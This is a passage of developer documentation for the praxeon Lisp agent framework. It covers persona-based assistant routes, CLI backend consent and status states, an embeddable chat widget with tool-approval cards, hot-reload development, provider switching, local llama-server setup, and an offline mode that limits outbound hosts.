- A turn that does not fit the model's context fails with `backend-turn-failed` and the reason
  `:too-long`. The message that did not fit is dropped from the conversation. When it was a tool's
  results that did not fit, they are dropped and the calls stay. The session can take another turn;
  when every turn ends this way, open a new session.
- Set `praxeon/agent-backend/local:*history-budget*` to less than the context llama-server was
  started with (`--ctx-size`), leaving room for the system prompt, the tools and the answer. The
  oldest exchanges beyond it are not sent. It is counted in estimated tokens, its default is 120000,
  which is more than many local models have, and it is read when a session opens.
- `close-session` waits for a tool call that is running, for up to 120 seconds, so that a tool is not
  stopped halfway. `praxeon/assistant:close-user-sessions` and `close-backend-sessions` wait too, on
  the thread that calls them.
- The app's MCP servers get a short list of ordinary environment variables and the ones the app
  names in `:environment`, not the whole environment of the app's process.

### An assistant with personas, for an app's own chat panel (`praxeon/assistant`)

The opt-in system `praxeon/assistant` serves several personas, each with its own conversation per
user, as a small JSON API under one prefix of the host app's (#1544). There is no page and no
iframe: the app's own chat panel calls these routes from its own page and draws the chat itself.

```lisp
(defvar *assistant*
  (praxeon/assistant:make-assistant
   :prefix "/assistant"
   ;; The list a request may see, in the shape of praxeon/persona:persona-choices (#1547).
   ;; An operator's persona is listed, and reachable, only for an operator.
   :personas (lambda (env)
               (praxeon/persona:persona-choices *library*
                                                :caller (if (operator-p env) :operator :user)))
   :agent-for (lambda (persona-id) (make-agent-for persona-id)) ; a NEW agent each call
   :conversation-key (lambda (env) (user-id-from-session env))  ; NIL refuses the request
   :backend *backend*))                                         ; optional

(praxeon/assistant:wrap-assistant *assistant* #'my-app)  ; the prefix to the assistant, the rest to MY-APP
```

The routes, all under the prefix:

- `GET /assistant/personas` answers `{"personas": [...], "default": ID}`: the personas this
  request may see, in order, each with `id`, `name`, `title`, `summary`, `accent`, `version` and
  exactly one of `icon` or `initials`. `default` is `:default-persona` when the request may see
  it, and otherwise the first persona.
- `GET /assistant/status` answers `{"state": STATE, "resets_at": SECONDS, "models": {...}}`. `STATE` is `"ready"`,
  `"not-installed"`, `"logged-out"`, `"offline"` (offline mode is on, so no CLI is started), `"usage-limit"`, `"vendor-consent-needed"`,
  `"billing-consent-needed"` or `"unknown"`, and `resets_at`, for a usage limit, is the Unix time it resets; otherwise it is `null`. `models` is described below. The body holds nothing else: no
  command output, version, account name or address. The state comes from the conditions that
  ended this user's turns: `praxeon/agent-backend:backend-not-logged-in`, `backend-not-installed`,
  `backend-offline-refused` and `backend-usage-limit` with a reset time (`:classify-error` replaces that rule). A usage limit
  is forgotten at its reset time, a sign-out after the conversations' idle time
  (`:conversation-idle-seconds`, 1800 by default), and `clear-backend-state` forgets a user's
  state at once. While offline mode is on and none of the backends may be used in it, the state is
  `"offline"` at every request. With `?check=1`, the assistant also asks `:backend` for its `backend-status`. A
  check can start a process, so it runs at most once in 30 seconds per backend
  (`*check-seconds*`) and never while a check of that backend is still running; a request in
  between gets the state the last check found. A request waits for a check at most 10 seconds
  (`*check-deadline-seconds*`) and then answers `"unknown"`. A check that started after a
  sign-out was recorded and finds the backend ready forgets the sign-out.

  A turn that succeeds ends the state at once. Each state is kept with the backend it is about, and
  only a turn on that backend ends it: with several in `:backend`, the first one's usage limit is
  still the answer while turns run on the second. A turn the user stopped ends no state. In an app
  that runs turns with its own `:responder` and gives several backends, the assistant does not know
  which one ran the turn, so a state that names its backend stays until its reset time, until a check
  finds a backend ready (not for a usage limit), or until the idle time. For both reasons, show such
  a state beside the chat and leave the chat usable: turns can be working while it is the answer.
- `models` in the status answer says what this user's conversations ran on (#1612). It has a key for
  each persona in the request's list whose conversation has started an agent-backend session, such as
  `{"lead": {"backend": "claude", "model": "claude-opus-5-6"}}`. `model` is the name the backend
  reported, or `null` when it reported none. A name that is the path of a model's file is cut to the
  file's name. The key is there once the backend has reported, which is during a session's first turn,
  and goes when a new session or a new conversation starts. With a `:responder`, it is what the
  responder's own `praxeon/agent-backend` session reported. Turns that praxeon's own agent loop runs
  (`:turns :agent`) are not in it, because the app chose their model in `:agent-for`.
- With a list in `:backend`, a turn runs on the first backend that is ready. Moving from the first
  one in the list to another vendor's, or to one billed per token, needs that user's consent. The
  app keeps the answers and gives two functions: `:vendor-consent`, called with the user's key and
  the vendors from and to, and `:consent`, called with the user's key and the vendor, for per-token
  billing. Without a true answer the turn fails with
  `praxeon/agent-backend/choice:vendor-change-consent-required` or `billing-consent-required`, and
  the status is `"vendor-consent-needed"` or `"billing-consent-needed"`. With neither function,
  nobody has agreed. Any answer but `NIL` is a yes, so return `NIL` for a stored "no". A turn's
  start and a status request both wait for these functions, with no time limit, so read a stored
  answer in them and ask the user elsewhere.

  ```lisp
  (praxeon/assistant:make-assistant
   :backend (list (praxeon/agent-backend/claude:make-claude-backend :auth :subscription)
                  (praxeon/agent-backend/codex:make-codex-backend))
   :vendor-consent (lambda (user from to) (agreed-to-change-p user from to)) ; the app's records
   ...)
  ```
- When the order comes from `PRAXEON_AGENT_BACKEND`, pass
  `(praxeon/agent-backend/choice:backend-candidates ...)` as `:backend`. If the setting names an API
  key, it is the first candidate and is marked `:consent-needed`, so no turn runs on it until
  `:consent` returns true. With a `:responder` or `:turns :agent`, `:backend` feeds the status route
  only, and the mark is not read. A backend passed by itself in first place is not asked about.
- An agent on a CLI backend calls the app's own tools through an MCP server the app gives
  `open-session` in `:mcp-servers`, and only the tools `:allowed-tools` names. On Codex:
  - the model gets the session's prompt and the app's tools and nothing else. The user's personal
    `AGENTS.md`, their MCP servers and Codex's own tools are left out. When Codex does not report that,
    as a version without the setting would not, `open-session` signals `codex-not-isolated`. The version
    measured is codex-cli 0.179.0;
  - Codex's own prompt, which is written for a coding agent, is not sent either. Give a `:system-prompt`;
    without one the session has a two-sentence general one;
  - praxeon starts the app's MCP servers and runs the calls, so naming a tool in `:allowed-tools` is the
    app's consent and nothing asks again. A name no server has is refused with
    `backend-option-unsupported`. The model gets a tool's result as text, and does not see a server's
    resources or prompts;
  - `open-session` waits for the servers to start, and signals `backend-mcp-servers-not-started`, with
    their names, when one did not. It waits `praxeon/agent-backend/codex:*server-start-seconds*` (25)
    for each answer and asks a silent server twice, so one that hangs is reported after about 50 seconds;
  - a server gets a few of the app's own environment variables: `HOME`, `LOGNAME`, `PATH`, `SHELL`,
    `TERM`, `USER`, `LANG` and `TMPDIR` on Unix, and the standard system ones on Windows, with
    `ALLUSERSPROFILE`, which ASDF needs. Pass anything else it needs, such as `CL_SOURCE_REGISTRY` or a
    database address, in the server's `:environment`;
  - a tool that is running when the user stops the turn runs to its end, and its result is not used;
  - `open-session` signals `codex-environment-not-off` when Codex does not report that the agent's
    access to files is off.
- On Windows a session's CLI is started with `aion/windows:spawn-in-job` (#1683):
  - the CLI inherits only its own pipes. Started with `sb-ext:run-program`, it could also inherit the
    output pipe of a program that the app was starting at the same moment, and reading that program's
    output then waited until the session ended;
  - the CLI and every process it starts end with the session, or when the app's process ends;
  - the command has to be an `.exe`. A `.cmd` or `.bat` file is refused with `backend-not-installed`,
    because `cmd.exe` would read the prompt on the command line by its own rules;
  - a long-running program that the app itself starts with `sb-ext:run-program` or `uiop:launch-program`
    can still hold another program's pipe in the same way. Start it with `aion/windows:spawn-in-job`.
- The consents are asked for when a session opens. A session that is already open keeps running
  turns after the user withdraws a consent. To end it, record the answer and then call
  `(praxeon/assistant:close-user-sessions assistant key)`, with the key `:conversation-key` returned
  for that user. It closes that user's sessions and the next turn asks again. A turn that is running
  is stopped and fails. The new session starts without the earlier turns.
- A request for which `:conversation-key` gives no user gets 403 from `personas` and `status`,
  and starts no check.
- Under `/assistant/p/ID/` is persona `ID`'s conversation: a `praxeon/web` app with
  `:surface :service` and that prefix, so its routes are the ones in "The chat as a JSON
  service" above: `POST /assistant/p/ID/api/conversations`,
  `POST /assistant/p/ID/api/conversations/CID/messages`,
  `GET /assistant/p/ID/api/conversations/CID/events`, and `POST /assistant/p/ID/api/cancel`, which
  stops the running turn and, with `Accept: application/json`, answers `{"cancelled": true}`. An
  `ID` the request may not see answers 404, and nothing is made for it. The first request for a
  persona makes its app; each user's first conversation with it calls `:agent-for`.

Stop also ends a turn run by a `praxeon/agent-backend` session (#1562). Claude Code and Codex are
asked to interrupt the turn, and the session stays open, so the persona still has the conversation
when the user writes again. A CLI that has not ended the turn after
`praxeon/agent-backend:*kill-seconds*` is stopped, and the next message opens a new session, which
has none of the conversation so far. That is also what happens with a backend of the app's own,
unless it has a method on `praxeon/agent-backend:session-open-p` that returns true for a session that
can take another turn. No reply is shown for a stopped turn, even when the backend finished it.
Tokens used before the stop are counted against the user's subscription or key as usual.

### A chat in the app's own page, themed by the app (`chat-fragment`)

`praxeon/chat-ui:chat-fragment` is a chat that a host app puts straight into its own page, with no iframe: a transcript, a status line and a composer with Send and Stop (#1544). `chat-fragment-js` connects it to a `praxeon/web` app served with `:surface :service` (see "The chat as a JSON service" above), such as one persona's app under `praxeon/assistant`:

```lisp
(:style (:raw (praxeon/chat-ui:chat-fragment-css)))
(:div :class "assistant-panel"            ; the host sizes this box; the chat fills its height
  (:raw (praxeon/chat-ui:chat-fragment :api "/assistant/p/lead")))
(:script (:raw (praxeon/chat-ui:chat-fragment-js)))
```

- **Requests.** `:api` must be a path on the page's own site: it starts with `/`, not with `//` or `/\`; it is not `/` alone and does not end with `/`, because the script adds `/api/...` after it and `//api/...` names another host; and it has no control character, because a browser's URL parser removes a tab or a newline. Before each request the script checks that the full URL is on the page's own origin, and makes no request when it is not. The script sends its requests from the host's page, so they carry the host's cookies, and the service's `:conversation-key` picks the user's conversation. It creates or finds the conversation and shows it so far. It posts each message, and polls for the turn's items only while a turn runs or a message waits for one. While a turn runs it shows the reply as the model writes it, at the end of the transcript, and a Stop button that posts `api/cancel`.
- **CSRF.** Every POST carries `:csrf-token` as the `X-CSRF-Token` header. It defaults to `hyperion/csrf:current-token`, which is the token of the request being answered, so a page rendered inside `wrap-session` and `wrap-csrf` needs nothing more. Outside `wrap-csrf` it is NIL and no header is sent.
- **Failures.** If the conversation could not be opened, the next message opens it first. A poll that fails is tried again after 2, 4, 8, 16 and then 30 seconds, six times at most. It is not tried again after a 4xx answer other than 404, or once the fragment has been removed from the page. A 404 means the conversation is gone, and the fragment opens a new one after the same waits, counted with the failures, so a service that keeps answering 404 is asked six times at most. A successful poll resets the count, and so does sending a message or pressing Stop.
- **Text.** Messages are shown as text, never as HTML, unless `:markdown` is true. A turn that failed shows the fragment's error label, not the error's text.
- **Formatted replies.** With `:markdown t`, `chat-fragment` shows each finished reply formatted, as `assistant-bubble` does: lists, tables, headings, code and emphasis (#1612). The service renders the HTML, and the script asks for it with `html=1`. Raw HTML in a reply is shown as text, an image as its alt text and a link as its text. The reply is plain text while it is being written, and the user's own messages stay plain text. A formatted reply has the class `px-chat-md`. A wide table or a long line of code scrolls in its own box.
- **Questions before a tool runs.** With the app's `:approvals` on (see "Asking the user before a tool runs" above), the transcript gets a card with the question, the tool's name, its arguments, the estimate if there is one, and a button for each choice. It warns when `untrusted` is true, and in milder words when it is `"unknown"`. More than 600 characters or 10 lines of arguments are cut, and then the card says how many characters are not shown and has a button that shows them all. The arguments are read left to right, and right-to-left text in them can still reorder the words within its line. The buttons for the choices are greyed (`aria-disabled`) and do nothing until they have been in view, in the same place and with nothing over them, for a second. So a double click on one question does not answer the next, and a click meant for something else, such as a dialog that was over the chat, is not an answer. A card that moves, for example when the user scrolls, waits again. The script sees what is over the card in its own page only. An app that shows the chat in an iframe must not put its own dialogs over the iframe while a question is open, and one that puts something with `pointer-events: none` over the chat must keep it off the card. The script does not see the open list of a `<select>` either, so keep one from opening over the card. The chat can be inside a shadow root when that root is open. In a closed one the choices never become usable, because the script cannot see what is there. An open card stays below the reply that is being written. When a button that has the focus is removed, the focus goes to what replaced it. Once decided, the buttons are replaced by what was decided. If an answer could not be sent, the card says so and the user can answer again. The card does not take the focus. While it waits it has the class `px-chat-approval-open`, which a host page can rely on, for example to mark a minimized chat that needs an answer.
- **Keys.** Enter sends, and Shift+Enter starts a new line.
- **More than one.** Every fragment in the page is connected at load. `window.pxChatStart(element)` connects one added later.

**Styles.** The fragment uses no Bulma class, and `chat-fragment-css` has no rule for `html`, `body` or `:root`: every selector starts with `.px-chat`. The host themes it with custom properties, set on the fragment or on any element around it. On a page with Bulma, each one falls back to Bulma's variable, so an app on Bulma gets its own colours with nothing set:

| Property | What it styles | Without it |
| --- | --- | --- |
| `--px-chat-font`, `--px-chat-font-size` | the text | the host's own font |
| `--px-chat-text`, `--px-chat-bg` | text and background | `--bulma-text`, `--bulma-scheme-main` |
| `--px-chat-accent`, `--px-chat-accent-text` | the user's messages and Send | `--bulma-link`, `--bulma-link-invert` |
| `--px-chat-reply-bg` | the replies | `--bulma-background` |
| `--px-chat-border` | the composer's borders | `--bulma-border` |
| `--px-chat-radius` | the corners | `--bulma-radius` |

The rules are not in a cascade layer, because an unlayered rule, such as each of Bulma's, wins over a layered one whatever its specificity. An element of the fragment with the `hidden` attribute is always hidden, even when a host rule sets `display` on buttons. `:labels` replaces any of the fragment's words (`:send`, `:stop`, `:placeholder`, `:input`, `:error`, `:stopped`, `:unavailable`), for the app's own wording or language. The card's words are `:approval-title`, `:approval-allow`, `:approval-decline`, `:approval-untrusted`, `:approval-untrusted-unknown`, `:approval-hidden` (which must have `{n}` where the number of characters goes), `:approval-show-all`, `:approval-allowed`, `:approval-declined`, `:approval-timeout` and `:approval-stopped`. A title, text or choice label that the app gives for one question comes before them.

### The assistant in a pane, with a persona picker (`praxeon/assistant-pane`)

The opt-in system `praxeon/assistant-pane` puts one chat per persona in `hyperion/kit/pane`, which the user docks, floats, drags, resizes and minimizes (#1544). It uses the routes of `praxeon/assistant` above:

```lisp
(:link :rel "stylesheet" :href (hyperion/assets:url :kit))
(:style (:raw (praxeon/assistant-pane:assistant-pane-css)))
...
;; at the end of <body>
(praxeon/assistant-pane:assistant-pane "assistant" "Assistant"
  :prefix "/assistant" :personas *personas*   ; as make-assistant takes them
  :persona saved-persona-id :saved saved-pane ; what the app kept from the two events below
  :dock-id "side")                            ; the page's element for a docked pane
(:script (:raw (praxeon/assistant-pane:assistant-pane-js)))
```

- **One script and one stylesheet.** `assistant-pane-js` has `pane-js` and `chat-fragment-js` in it, and `assistant-pane-css` has `chat-fragment-css`.
- **Personas.** Each keeps its own conversation. The picker is in the pane's header, and there is none for one persona. A persona's chat makes no request until it is first shown, and then stays in the page, so a turn goes on and a half-written message is kept while the user looks at another persona. Its `:accent` colours its chat, with black or white text on it, whichever is easier to read. Its name is on each of its replies.
- **What the app keeps.** `pane:change` says where the pane is, and `assistant:persona` which persona the user chose, in `event.detail.id`. Both bubble. Pass them back as `:saved` and `:persona`.
- **A question that waits.** When a persona that is not shown asks before a tool runs, a line above the chat names it. When the pane is minimized, the launcher shows that something waits, whichever persona asked. A persona whose chat has not been shown since the page was loaded is not known to wait. A chat that comes into sight is scrolled to its open question.
- **The backend's state.** The pane shows a line such as "The assistant's program is not signed in." with a "Check again" button, from the status route. It asks when the pane is first open, after a turn that did not finish, and after a reply while the line shows. The assistant checks a backend at most once in 30 seconds. `:status nil` turns this off.
- **On a phone.** In a window narrower than `:breakpoint`, the pane starts minimized while the side panel is out of sight, and the launcher opens it over the page. `pane:change` is not dispatched for that, so what the app saved for a wide window stays.
- **Words and style.** `:labels` replaces the chat's words, `:texts` the pane's, and `:assistant-texts` those in `+assistant-pane-texts+`, such as `:logged-out`; an empty string shows nothing for that state. `:icon` is a function that draws a persona's `:icon`, and `:header` and `:footer` write the app's own parts. The `--px-chat-*` and `--hy-pane-*` properties are the theme.

`praxeon/examples/assistant-pane` is a page with all three states and two personas. It needs no model: `(praxeon/examples/assistant-pane:start)`, then open `http://127.0.0.1:8080/`.

### Talk to Elise in your language

Elise ships an i18n dictionary (`examples/elise/resources/i18n/{en,es,ru}.json`) —
**drop a `<code>.json` file to add a language**. The chat page shows a small
language switcher (**EN · ES · RU**); the choice rides a `lang` cookie (and honors
`?lang=ru` or the browser's `Accept-Language`).

Beyond the chrome, Elise **converses in the selected locale**: a **translator
agent** renders your message into English for Elise and her reply back into your
language — Elise always deliberates in English, so her history and the (English)
crisis cues stay in one language, and localized crisis resources are appended in
yours. The translator is its own agent with its own model — point it at a fast,
multilingual model (see §8, `PRAXEON_TRANSLATE_MODEL`) while Elise thinks on a
stronger one. (This is the interceptor "edge effect" — `translate-in → run-turn →
translate-out` — see Hyperion's *Interceptors, reimagined*.)

### Hot-swap development (edit code, see it live)

The easy path is one call — **`(praxeon/elise:dev)`**. It keeps a *persistent*
Elise agent, serves the web app with `:dev t` on port 8080, and watches the source
tree. Edit a file, save, and the browser refreshes with your change — **and the
conversation is preserved.**

```lisp
(ql:quickload :praxeon/elise)
(praxeon/elise:dev)          ; persistent Elise + watcher; open http://127.0.0.1:8080
;; ... edit src/*.lisp or examples/elise/elise.lisp, save, keep chatting ...
(praxeon/web:unwatch)        ; stop the watcher + server
```

On each save you'll see `[dev] reloaded <file>` in the REPL — or `[dev] compile
failed: …` / `[dev] reload error: …` if you introduce an error, in which case the
server keeps running on the last good code so nothing is lost. From a shell,
`cons dev` does the same and drops you into the REPL with it running.

**Stopping it.** Call **`(praxeon/web:unwatch)`** — with no arguments it stops both
the watcher thread *and* the server it manages (it defaults to the active session).
Note the asymmetry: `dev` lives in `praxeon/elise` (it's Elise-specific), but the
stopper is the generic `praxeon/web:unwatch`, because the watcher is framework-level.
The server stops at once; the poll thread exits on its next tick (~½ s). To restart,
just call `(praxeon/elise:dev)` again. To tear down the whole image (which kills
everything, since it all lives in that one REPL), press **Ctrl-D** — that's also the
reliable hammer if `unwatch` ever seems wedged.

#### How the watcher works

`praxeon/elise:dev` calls the generic `praxeon/web:watch`, handing it a *builder*
thunk that starts the server around a persistent agent. `watch` then:

1. **Snapshots** the modification time (`file-write-date`) of every `.lisp` file
   under the watched roots (`src/` and `examples/elise/`), and starts a background
   poll thread.
2. **Polls** every ~0.5 s: re-reads those times and diffs them against the
   snapshot. When one is new or newer, it calls `reload!`.
3. **`reload!`** recompiles the changed file(s) (`compile-file` + `load`). On a
   **clean compile** it stops the old server, calls the builder again to start a
   fresh one — *reusing the same agent* — and bumps a reload epoch. On a **compile
   error** it leaves the running server untouched and records/prints the error.
4. Pages served with `:dev t` embed a tiny poller of `GET /api/reload-epoch`; when
   the epoch changes, the page calls `location.reload()` — so the tab refreshes
   itself.

The crucial property: **the agent lives in the builder's closure, *outside* the
server**, so rebuilding the server never touches the conversation. *State ≠
server.* (Caveats: `file-write-date` has 1-second resolution, so two saves within
the same second may wait for the next poll; and if your app runs on Woo, run one server per
image, because Woo's libev does not allow two at once.)

#### Finer control (any app, or single-`defun` swaps)

Without the watcher you can drive it by hand — start non-blocking with
`(praxeon/elise:start-web :dev t)`, recompile just the changed `defun` (`C-c C-c`
in SLIME/Sly; "Load File" or inline-eval in VS Code Alive — **in the same image as
the server**), then `(praxeon/web:mark-reloaded)` to refresh tabs. Render/handler
**functions** hot-swap this way because the server calls them by name; values
captured at start (`title`, `intro`, `port`) and the route set need the server
rebuilt — which `reload!` does for you, reusing the agent. The **repl-workflow**
skill has the full rules and the two Lisp gotchas behind them.

## 6. Inspect with the studio

Instead of the built-in loop, drive an agent yourself and watch it — the studio
renders the live image (all provider-neutral):

```lisp
(defparameter *e* (praxeon/elise:make-elise))
(praxeon/studio:describe-agent *e*)                 ; provider, model, budget, means
(praxeon/actor:run-turn *e* "I've been feeling overwhelmed.")
(praxeon/studio:show-transcript *e*)                ; the whole conversation, rendered
```

For an agent that has **tools** (means), `(praxeon/studio:trace-turn agent "…")`
prints one turn's `deliberate → act → result → answer` steps. `agent-summary`
returns the same data as a plist (the hook a future graphical/REST studio uses).

**Live progress** — to report what an agent is doing *between* request and
response (a CLI status line), bind a `status-observer` around the turn:

```lisp
(praxeon/event:with-observer ((praxeon/studio:status-observer))
  (praxeon/actor:run-turn *e* "add 2 and 3"))
;;   … thinking
;;   → add(a=2, b=3)
;;   ← 5
;;   … thinking
```

The loop emits neutral events (`:deliberating` / `:tool-call` / `:tool-result` /
`:answer`); the observer renders them. Elise's `start` already does this. Because
the events are plain data, a web client can render the same stream over SSE.

## 7. Watch the studio live (editor-connected REPL)

The studio functions are **on-demand** — you call them to look. To watch an agent
*while* you work with it, use a **shared live image**: run a Swank/Slynk server in
the SBCL process and connect your editor (Emacs **SLIME/Sly**, VS Code **Alive**).
One image, two views — a chat/eval REPL and your editor's inspector — over the
*same* agent.

A second plain terminal does **not** work: each `sbcl` is a separate image and
can't see an agent living in another process. (And `(elise:start)`'s loop blocks
on input, so you can't interleave studio calls with it either.)

1. Start the server (many keep a `swankd`-style shell alias for this):
   ```lisp
   (ql:quickload :swank)
   (swank:create-server :port 4005 :dont-close t)
   ```
2. Connect your editor — Emacs: `M-x slime-connect` → `localhost` / `4005`.
3. In the connected REPL, load Praxeon and keep the agent in a **global**:
   ```lisp
   (ql:quickload :praxeon/elise)
   (defparameter *e* (praxeon/elise:make-elise))
   ```
4. Chat and inspect the same agent, interleaved — this *is* the live studio:
   ```lisp
   (praxeon/actor:run-turn *e* "I've had a rough week.")
   (praxeon/studio:show-transcript *e*)     ; watch it grow
   (praxeon/studio:describe-agent *e*)
   ```
   In SLIME you can also `M-x slime-inspect` the agent to browse its history,
   provider, and means interactively.

**Skip `(elise:start)` here** — that blocking loop is for a bare terminal. In a
connected image the REPL *is* the interface, and the global `*e*` is always
inspectable. (To run the chat loop *and* inspect concurrently, run it in a thread:
`(sb-thread:make-thread (lambda () (praxeon/elise:start)))`.)

> A continuous, streamed trace (events emitted as the loop runs) is a roadmap
> item — the studio "live-trace events." Today the studio is on-demand.

## 8. Switch providers or models

With per-provider vars set (step 1), switching is one line in `.env`:

```sh
PRAXEON_LLM_IMPL=anthropic        # <-> openrouter, ollama, llama-cpp, openai, meta
```

### Which local runtime to use

For a model that runs on your own machines, use llama.cpp's `llama-server` through the
`llama-cpp` backend. It is the default local runtime, and the only one the offline service and its
images use: `deploy/llama-server` and `deploy/llama-server-cuda` build it from the release
`llama-cpp.pin` names, without the RPC backend. The next section says how to run it.

Ollama, through the `ollama` backend, stays supported for development on your own machine. Do not
use it for the offline service or for anything that has to be certified, for these reasons:

- Ollama's API has no authentication by default. Any program that can reach its port can use
  its models, pull new ones and delete them.
- Ollama has had serious vulnerabilities. CVE-2024-37032 was a path traversal in pulling a model
  that allowed remote code execution.
- A local Ollama server also serves cloud models through the same local address (#1171). A check
  that allows only loopback addresses, such as offline mode's, would therefore allow a request
  that Ollama sends on to ollama.com. `praxeon/llm:ollama-model-location` asks Ollama where a
  model runs, but it is a separate check that an app has to call.

LM Studio is in the same position as Ollama: it is fine for development, but the tree neither
builds nor checks it.

Nothing defaults to Ollama. With no settings, the chat backend is `anthropic`. The `openai`
backend has no default address, and there is no default embedding backend (#1455). Ollama's
address, `http://localhost:11434/v1`, is used only when an app names the `ollama` backend.

### A local llama.cpp server (`llama-cpp`), and offline mode

The `llama-cpp` backend talks to llama.cpp's `llama-server`, which serves the OpenAI-compatible
`/v1/chat/completions`, `/v1/embeddings` and `/v1/rerank` endpoints for the model it was started
with (#1455). It runs out of process, so a fault in its model-file parser cannot corrupt the
Lisp image. Its settings are `PRAXEON_LLAMA_CPP_MODEL` (required), `PRAXEON_LLAMA_CPP_BASE_URL`
(default `http://127.0.0.1:8080/v1`, llama-server's own default address) and
`PRAXEON_LLAMA_CPP_API_KEY`, sent as a Bearer token. Embeddings use the same backend name:

```sh
PRAXEON_LLM_IMPL=llama-cpp
PRAXEON_LLAMA_CPP_MODEL=<the chat model the server was started with>
PRAXEON_LLAMA_CPP_API_KEY=<a key from the server's --api-key-file>

PRAXEON_EMBED_IMPL=llama-cpp
PRAXEON_EMBED_BASE_URL=http://127.0.0.1:8081/v1     # a second llama-server, started with --embeddings
PRAXEON_LLAMA_CPP_EMBED_MODEL=<the embedding model that server was started with>
PRAXEON_EMBED_DIMENSIONS=<that model's width>
```

Each llama-server process serves the one model it was started with, so a service that uses a
chat model and an embedding model runs one server for each, on its own port.

**How to run llama-server for this service.** These are the flags #1455 lists. They were not
run on the machine this was written on, so check them against your llama.cpp release:

- `--host 127.0.0.1`, so the server accepts connections from this machine only;
- `--offline`, so it never downloads anything;
- `--no-webui` and `--no-slots`, which turn off the browser interface and the `/slots` endpoint;
- `--api-key-file <path>`, so a request needs one of the keys in that file. Without it,
  llama-server answers any request that reaches it. Use the file rather than `--api-key`, which
  puts the key on the command line, where other users of the machine can read it in the process
  list. llama-server's `/tokenize` needs the key too: give it to
  `praxeon/retrieval:make-llama-server-tokenizer` as `:api-key`;
- `-m <path>`, a fixed path to a model file you have checked;
- a build without `GGML_RPC`.

Never use `-hf`, `--model-url` or `--docker-repo`: each downloads a model.

**Offline mode.** Set `PRAXEON_OFFLINE=1` (or `true`, `yes`, `on`) for a deployment that must
use only models it named. While it is on, a chat, embedding or rerank provider made without a
model named for it signals `praxeon/conditions:missing-provider-setting`, whose report says that
offline mode is why. No backend's default model is used, not Anthropic's, Meta's or Voyage's.
`praxeon/llm:offline-p` reads the setting.

While offline mode is on, a provider also sends only to an allowed host (#1459). The allowed
hosts are:

- loopback ones (`localhost`, `127.0.0.0/8`, `::1`), which need no setting;
- the names in `PRAXEON_OFFLINE_HOSTS`, a comma-separated list such as
  `llama-chat,llama-embed.rag.svc.cluster.local`. Each entry is compared with the URL's host
  exactly, ignoring case. There are no wildcards, and an entry has no port. An address on the
  local network, such as `10.0.0.5`, is allowed only if it is listed.

A URL whose host is not allowed signals `praxeon/conditions:offline-host-refused`, which names the
host and the setting. Its `offline-host-refused-reason` says why:

- `:not-allowed`: the host is not loopback and is not listed.
- `:proxy`: the host is listed but is not loopback, and `HTTPS_PROXY` or `HTTP_PROXY` is set and
  would carry the request. The request would reach the proxy, which is not on the list. Unset the
  proxy for this process.
- `:unparseable`: the URL has no host that can be checked, the HTTP client would read another host in
  it, or a provider that sends over HTTP was made with no URL at all.

The check runs when each provider is made: chat, embedding, rerank and image providers, from the
environment or with `make-instance`, and the Tika parser and the llama-server tokenizer. So a
missing or mistyped base URL fails at startup, not on
the first request. It runs again for each request, which catches a provider made before
`PRAXEON_OFFLINE` was turned on. While offline, a request to an allowed host follows no redirect,
so it reaches only the host that was checked. The refusal is not a `provider-request-failed`, so
code that falls back to another provider on a failure does not fall back on it.
`praxeon/llm:check-offline-url` makes the check for an app's own URL.

Praxeon's other code that sends requests makes the same check, with the same allowed hosts:

- `praxeon/web-search:tavily-search` checks `*endpoint*` before it sends.
- In `praxeon/web-page`, `public-fetch` checks the page's URL before it looks up the host, so not
  even a DNS query is sent. It reads only public pages, so while offline it refuses every page.
  `tavily-extract` checks its endpoint when the reader is made and again for each page.
- `praxeon/trace`'s OTLP exporter checks its collector's URL in `make-otlp-exporter`, and again for
  each batch. A batch that is refused is counted and logged as a failed batch, like any other.
- In `praxeon/mcp`, `make-connection` checks a `:url`. The client checks it again before each
  request, before it asks for a token.

**No vendor's command-line agent runs while offline mode is on.** The Claude Code and Codex CLIs send
each turn to their vendor, and praxeon cannot see or limit where they connect. So
`PRAXEON_OFFLINE_HOSTS` does not let one run. This holds for a subscription and for an API key, and for
a backend the app opens itself as well as one `choose-backend` picks:

- `praxeon/agent-backend:open-session` signals `backend-offline-refused` before any process starts. It
  is a different condition from `backend-not-logged-in`.
- A session opened before offline mode was turned on signals it at its next turn. Nothing is sent, and
  the session is closed.
- `backend-status` runs nothing and answers `:offline`. A status check starts the CLI too, and the CLI
  may contact its vendor then.
- `choose-backend`, `first-ready-backend` and `detection-summary` say that offline mode is why.
- `praxeon/claude-code`'s hook does not start the `claude` CLI to summarise a tool's output, and
  passes the output through unchanged.

The local model backend (`PRAXEON_AGENT_BACKEND=local:llama-cpp`) runs while offline mode is on. It
refuses an address that is not on this machine, also one `PRAXEON_OFFLINE_HOSTS` lists.

A backend an app writes is refused too, unless it defines a method on `backend-works-offline-p` that
returns true. Its session then answers `session-backend` with the backend, so that a turn can be
checked. Do this only for a backend that sends nothing to a host that is not allowed.

Praxeon does start the program an app names for an MCP server over stdio (a `:command` in
`praxeon/mcp`). It cannot see where that program connects, so check each one yourself.

A test sweeps `praxeon/src` for calls to `aion/http-client`'s `send-request`, `fetch-public` and
`open-response-stream`, and fails on one that is not checked, so a new caller has to make the
check too.

`praxeon/mcp:oauth-token-source` gives its `aion/oauth` broker the same check, so every request the
broker makes, including those of a sign-in the app starts, goes only to an allowed host. Make the
token source before the app uses the broker, or pass
`:url-checks '(praxeon/llm:check-offline-url)` to `aion/oauth:make-broker`. The broker's own rules
still apply: it refuses an internal address, even an allowed one, unless the app gives it an
`:address-policy` that permits that address. Two things are not checked: the authorization page that
the user's browser opens, and what a token source of the app's own sends. An app whose token source
is a function over an `aion/oauth` broker passes `:url-checks` to that broker itself.

The setting covers what praxeon sends. An offline deployment pairs it with:

- a Kubernetes `NetworkPolicy` that denies egress from the pods, except to the services the
  deployment names;
- model files mounted read-only, so nothing can download a replacement;
- `HF_HUB_OFFLINE=1` and `TRANSFORMERS_OFFLINE=1` in the environment of any Python service, such
  as an embedding or rerank server built on Hugging Face libraries;
- `RAGAS_DO_NOT_TRACK=true` for an evaluation job that runs Ragas, which otherwise sends usage
  data.

### An offline question-answering service (`praxeon/service`)

`praxeon/service` is a program that answers questions from a deployment's own documents with local
components only (#1517). [`deploy/praxeon-service`](../../deploy/praxeon-service/README.md) builds it
into a container image. It runs only with `PRAXEON_OFFLINE` on. To run it from a REPL, set the
settings below, load the system and call `(praxeon/service:serve (praxeon/service:start-service))`.

| Request | What it does |
|---|---|
